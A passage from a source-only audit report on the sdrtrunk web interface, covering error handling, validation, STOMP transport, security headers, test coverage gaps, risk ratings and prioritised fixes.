| `InternalServerException` | 500 |
| `MethodArgumentNotValidException` | 422 |
| `MethodArgumentTypeMismatchException` | 422 |
| `AccessDeniedException` | 403 |
| `AuthenticationException` | 401 |
| `HttpMessageNotReadableException` | 400 |

**Correct:** RFC 9457 shapes are consistent. `urn:sdrtrunk:error:*` URNs are used for type discrimination. Rejected values are sanitised before logging (credential fields redacted).

**Incorrect:**
- `FxThreadHelper` timeout throws `RuntimeException`, which has no handler → surfaces as opaque Spring Boot 500 (see F-14)
- No `@ExceptionHandler(Exception.class)` fallback that logs and returns a safe 500 — unhandled `RuntimeException` subtypes (e.g., `NullPointerException` in a service) go to Spring's default error handling, which may expose stack trace details in some configurations

---

## 7. Cross-Cutting Assessment

### 7.1 Validation

**Backend:** `@Valid` annotations on request bodies in controllers trigger `MethodArgumentNotValidException` → 422 with per-field error map. `BadRequestException` thrown manually for semantic validation. Coverage is good where `@Valid` is applied.

**Gap:** Some mutation endpoints accept raw string fields (`color`, `protocol`, `type`) that are validated by `Enum.valueOf` or business logic. If an invalid value slips past `@Valid`, it surfaces as `IllegalArgumentException` → 422. This is acceptable but the 422 shape will not include a `field` pointer — harder to surface to the user.

**Frontend:** Client-side validation is minimal. Most forms submit and rely on 422 responses to show inline errors. No `zod` schema validation on form values before submission.

---

### 7.2 Error Handling

**Backend:** `ProblemDetail` shapes are returned consistently. The `getApiErrorMessage()` helper in `client.ts` correctly extracts `detail` from ProblemDetail JSON.

**Frontend:** Individual components use `try/catch` around mutation calls and display inline error banners. However, without an `ErrorBoundary` (F-01), any synchronous state corruption downstream of an error will crash the page.

**Gap:** STOMP message parse errors (malformed JSON) are not caught in `useStompSubscription`. If a backend publishes a malformed message on a topic, the `JSON.parse` will throw an uncaught exception that React propagates as an unhandled promise rejection (or synchronous render error if the state update triggers an invalid-shape render).

---

### 7.3 Loading and Empty States

**Correct:** Most pages show loading spinners during initial REST fetch (TanStack Query `isLoading`). Most pages show empty-state messages when query returns an empty array.

**Gap:** STOMP-only data (e.g., calibration progress, JMBE install progress) shows no loading state while waiting for the first STOMP message. If the STOMP connection is temporarily down, the UI shows stale or no data with no indication.

---

### 7.4 Routing

Routing is `createBrowserRouter` (HTML5 history). `sanitizeRedirectPath` guards the `next` query parameter on `/login`. All routes lazy-loaded.

**Gap:** `/monitoring/events` route not registered (F-08). No broad error fallback for unmatched paths (404 page should be verified).

---

### 7.5 Concurrency and Race Conditions

**Frontend:** TanStack Query's `staleTime` / `gcTime` defaults prevent most stale-fetch races. Mutation results trigger cache invalidation correctly in most pages.

**Backend:** `FxThreadHelper` dispatches mutations to the FX thread serially via `CountDownLatch`. This serialises FX-thread mutations correctly but means concurrent REST mutations queue on the FX thread under load.

**Gap:** A rapid double-submit (e.g., double-clicking a "Start Channel" button) will result in two `POST /channels/{id}/start` requests. The first may succeed and the second fail with a conflict error. The UI does not disable the button during inflight mutations in all cases.

---

### 7.6 Dirty-Form Handling

**Not implemented.** See F-02. This is the single most dangerous data-loss gap for an SDR operator making configuration changes.

---

### 7.7 Accessibility and Responsiveness

**Not audited in depth.** The application uses Tailwind + shadcn/ui components, which provide reasonable baseline accessibility (ARIA roles on buttons, keyboard navigation in modals). No screen-reader testing was performed.

Responsive design: Phase 7 checkboxes indicate this is planned but not yet polished. The Spectrum canvas and some tuner detail tables will overflow on small viewports.

---

### 7.8 Persistence and Reload

After a hard page reload:
- Auth credentials re-read from `sessionStorage` (survives reload within same tab)
- TanStack Query cache is cleared; all data re-fetched from REST
- STOMP connection re-established by `AppShell`
- Spectrum binary WS re-established by `SpectrumView`

**Gap:** `sessionStorage` credential persistence enables seamless reload but contradicts the plan's security requirement (F-05). If the user opens a new tab at the same origin, `sessionStorage` is **not** shared between tabs (this is by spec), so the user would need to log in again in the new tab — a usability inconsistency.

---

### 7.9 Upgrade and Migration Behavior

**Playlist XML:** Jackson XML migration is not version-gated. Adding new required DTO fields without `@JsonProperty(required=false)` defaults will break deserialization of existing playlist files on upgrade.

**Preferences:** Same risk. No explicit schema versioning observed.

**Frontend-to-backend version skew:** No `X-API-Version` header or `version` field in `GET /system/info` response was confirmed in scope of this audit. If a user runs an older frontend against a newer backend (or vice versa), there is no negotiation mechanism.

---

### 7.10 Security: CORS, CSP, and Origin Policy

| Control | Status |
|---|---|
| CORS for `/api/**` | ✅ `WebConfiguration.addCorsMappings` with configurable `web.cors.allowed-origins` |
| CORS for `/ws/spectrum` | ✅ `BinaryWebSocketConfiguration` CORS handler |
| CORS for `/ws/stomp` (SockJS) | Spring WebSocket CORS handled by `WebMvcConfigurer` registration; same `allowedOrigins` applied |
| CSP | ❌ Not configured (see F-06) |
| CSRF | Disabled (correct for stateless API) |
| Clickjacking (`X-Frame-Options`) | Not verified — not set by `BasicAuthSecurityConfig`; Spring Security default may add it |
| `X-Content-Type-Options` | Not verified |
| HSTS | Not applicable (HTTP-only LAN deployment) |

**Open-redirect:** Properly guarded by `sanitizeRedirectPath`.

---

### 7.11 Observability

**Backend:** `WebLogBuffer` ring buffer feeds `DiagnosticsController`. Spring's default `/actuator` endpoints are not enabled for external access (not observed in security config).

**Frontend:** No Sentry, no `window.onerror` global handler, no structured error reporting. Without an ErrorBoundary (F-01), uncaught render errors produce no log output visible to the operator.

---

### 7.12 Live Transport Lifecycle

**STOMP:**
- Connect → subscribe in `AppShell` on mount
- Disconnect on `AppShell` unmount
- 5-second reconnect delay
- No heartbeat (see F-10)
- Topics remain subscribed for the lifetime of the page, correctly cleaned up in `useStompSubscription` return function

**Binary WS (Spectrum):**
- Opened by `SpectrumView` on mount with exponential backoff reconnect
- Close on component unmount (confirmed)
- No auth challenge — spec-alignment with `/ws/**` exemption

**Chunked audio:**
- `MediaSource` + `SourceBuffer` approach; buffer trim prevents unbounded growth
- Auth header injected via `fetch` (not native browser download) — correct for Basic auth
- Connection refresh on 401 triggers re-login

---

### 7.13 Performance

No load testing was possible with source-only review. Observations:

- `RecordingList` 15-second poll: acceptable for LAN
- `Diagnostics` 5-second poll: acceptable
- Spectrum canvas: 60 fps paint loop; performance depends on bin count (up to 2048+ bins); no FFT decimation on the frontend
- STOMP message throughput for a heavily trunked P25 system could be high (`/topic/events` fires on every decoded frame); `NowPlaying` and `Dashboard` receive all events and must filter client-side

---

### 7.14 Test Coverage

| Area | Tests Present | Gap |
|---|---|---|
| `AliasController` | Via `Phase2ControllerTest` / `Phase3ControllerTest` | Partial |
| `CalibrationController` | `CalibrationControllerTest` | ✅ |
| `ChannelMapController` | `ChannelMapControllerTest` | ✅ |
| `IntegrationController` | `IntegrationControllerTest` | ✅ |
| `MapController` | `MapControllerTest` | ✅ |
| `PlaylistController` | `PlaylistControllerTest` | ✅ |
| `MutationRateLimiter` | `MutationRateLimitedControllerTest` | ✅ |
| `ChannelController` | None | ❌ No test for start/stop/CRUD |
| `BroadcastController` | None | ❌ |
| `AudioController` | None | ❌ |
| `DiagnosticsController` | None | ❌ |
| `RecordingController` | None | ❌ |
| `TunerController` | None | ❌ |
| `SystemController` | None | ❌ |
| `IconController` | None | ❌ |
| `JmbeController` | None | ❌ |
| `PreferenceController` | None | ❌ |
| `SpectrumController` | None | ❌ |
| Frontend unit tests | None | ❌ No Vitest/Jest tests in `web/` |
| E2E tests | None | ❌ Phase 7 unchecked |

The `MutationRateLimitedControllerTest` and Phase2/3 tests provide meaningful coverage for the tested areas. However, the two highest-risk controllers (`ChannelController`, `BroadcastController`) have zero test coverage.

---

## 8. End-to-End Results

No live server was available during this audit. All E2E flows listed below were assessed by static analysis only.

| Flow | Method | Result | Notes |
|---|---|---|---|
| Login → Dashboard → live STOMP status updates | Static analysis | ✅ Wiring correct | Cannot confirm STOMP reconnect behavior |
| Tune SDR → open Spectrum view → binary WS frames | Static analysis | ✅ Frame decode correct | Cannot confirm frame timing |
| Start a channel → observe `/topic/channels/state` update | Static analysis | ✅ Bridge wiring present | Rate limiter gap (F-03) means no protection against floods |
| Create alias → assign identifier → save | Static analysis | ⚠ Partial | No dirty-form protection (F-02) |
| Complete recording → RecordingList updates | Static analysis | ❌ Gap | Only via 15s poll; no STOMP push (F-07) |
| Navigate away from unsaved channel edit | Static analysis | ❌ Data loss | No useBlocker (F-02) |
| Page crash (component throw) → recovery | Static analysis | ❌ No recovery | No ErrorBoundary (F-01) |
| STOMP heartbeat idle → proxy timeout → reconnect | Static analysis | ❌ Silent loss | No heartbeat config (F-10) |
| Auth credential XSS read from sessionStorage | Static analysis | ⚠ Theoretical risk | Depends on XSS vector; no CSP (F-06) |
| Install JMBE → live progress via STOMP | Static analysis | ✅ Topic wiring present | In-controller publish pattern confirmed |
| Calibrate tuner → live progress via STOMP | Static analysis | ✅ CalibrationSection subscribes correctly | |
| RadioReference import → playlist update | Static analysis | ✅ Import flow present | |
| Rate limit flood on channel start | Static analysis | ❌ Unprotected | F-03 — no limiter on ChannelController |
| POST /recordings/decode with large .bits file | Static analysis | ⚠ No rate limit | CPU exhaustion possible |

---

## 9. Risk Summary

### Release Risk: **HIGH** (for public beta), **MEDIUM** (for trusted-LAN internal use)

The absence of F-01 (ErrorBoundary) alone makes this unsuitable for a public release. Any unhandled render error causes a full UI crash with no recovery path. For a trusted-LAN deployment where the operator controls the browser, this is a known and manageable risk if the operator knows to reload.

### Data-Loss Risk: **HIGH**

F-02 (dirty-form) is a near-guaranteed data-loss experience for any operator who modifies configuration. There is no workflow where a new user would not accidentally discard changes on their first session.

### Regression Risk: **MEDIUM**

F-11 (hand-maintained API client) is the primary regression driver. Each backend change that is not reflected in `client.ts` compiles silently and fails at runtime. TypeScript `strict` mode catches shape mismatches but only where types are actually declared.

### Operational Risk: **MEDIUM**

F-10 (no STOMP heartbeat) creates silent message loss in reverse-proxy deployments. F-07 (recordings not pushed) creates 15-second blind spots. Both are low-severity individually but compound into a "missing data" experience for operators.

### Concurrency and Integrity Risk: **LOW**

FX-thread serialization via `FxThreadHelper` is sound. Double-submit is possible but results in a conflict error rather than silent data corruption.

### Security Risk: **HIGH** (for internet-facing), **MEDIUM** (for LAN)

For the intended LAN use case:
- No CSP (F-06) is a high risk if user-controlled strings are ever mishandled
- Credentials in sessionStorage (F-05) is a medium risk without an XSS vector, but sets a bad precedent
- Missing rate limits on ChannelController / BroadcastController (F-03, F-04) are a medium risk for an untrusted LAN segment

For any internet-facing deployment (not the stated design intent), the risk escalates to Critical.

---

## 10. Recommended Actions

### Immediate (before beta)

| Priority | Action | Finding |
|---|---|---|
| P0 | Add `ErrorBoundary` to `App.tsx` wrapping all route `<Suspense>` wrappers | F-01 |
| P0 | Add `useBlocker` / `beforeunload` guard to all editor components (`ChannelDetail`, `AliasList`, `Broadcasts`, `Settings`, all forms with unsaved state) | F-02 |
| P0 | Inject `MutationRateLimiter` into `ChannelController` — at minimum on start, stop, create, update, delete endpoints | F-03 |
| P0 | Inject `MutationRateLimiter` into `BroadcastController` | F-04 |
| P1 | Move Basic auth credentials from `sessionStorage` to a module-level closure in `authStore.ts`; accept session loss on page refresh as the correct security trade-off | F-05 |
| P1 | Add a minimum `Content-Security-Policy` header via `WebConfiguration` HTTP response interceptor or Spring Security `headers()` | F-06 |

### Near-Term (current phase completion)

| Priority | Action | Finding |
|---|---|---|
| P1 | Implement `/topic/recordings` — wire `RecordingService` completion events into `WebEventBridgeService`; add subscription to `RecordingList.tsx` | F-07 |
| P1 | Build `EventController` (`GET /api/v1/events` with filters) and `EventTable` page; register `/monitoring/events` route | F-08 |
| P2 | Add `GET /system/resources` mapping to `SystemController`; add `systemApi.getResources()` to `client.ts` | F-09 |
| P2 | Configure STOMP heartbeat: `heartbeatIncoming: 10_000, heartbeatOutgoing: 10_000` in `stompStore.ts`; matching server heartbeat in Spring STOMP config | F-10 |
| P2 | Create `FxThreadTimeoutException`; throw it from `FxThreadHelper`; add `@ExceptionHandler` → 503 in `GlobalExceptionHandler` | F-14 |
| P2 | Add rate limiting to `POST /recordings/decode` (file upload / JMBE decode endpoint) | §6.15 |
| P2 | Add `ChannelController` and `BroadcastController` `MockMvc` tests covering all mutation paths | §7.14 |

### Structural / Architectural Follow-Ups

| Priority | Action | Finding |
|---|---|---|
| P2 | Adopt `npm run generate-api` as the canonical source for `client.ts`; remove hand-written API types | F-11 |
| P2 | Reconcile `calibrationApi.getStatus()` path, diagnostics report HTTP methods, and all plan-vs-client deviations against the OpenAPI spec | F-12, F-13 |
| P3 | Extract inline STOMP subscription logic into named hooks (`useLiveEvents`, `useChannelState`, `useSystemStatus`) for testability | F-16 |
| P3 | Verify and document `X-Frame-Options: DENY` and `X-Content-Type-Options: nosniff` are set by `BasicAuthSecurityConfig` | §7.10 |
| P3 | Document the `/ws/**` unauthenticated design decision in `BasicAuthSecurityConfig` with a reference to the Phase 7 JWT upgrade path | §6.1 |

### Phase 7 Prerequisites

| Action | Dependency |
|---|---|
| JWT auth (`AuthController`, access + refresh tokens) | Required to fully resolve F-05 and F-06 |
| Reverse-proxy base-path (`server.servlet.context-path` + `VITE_BASE_URL`) | Required for F-10 proxy idle-timeout context |
| E2E suite (Playwright) covering all P0 flows | Required to close §7.14 test gap |
| Responsive design pass | Required for tablet/mobile operators |

---

*End of audit report.*
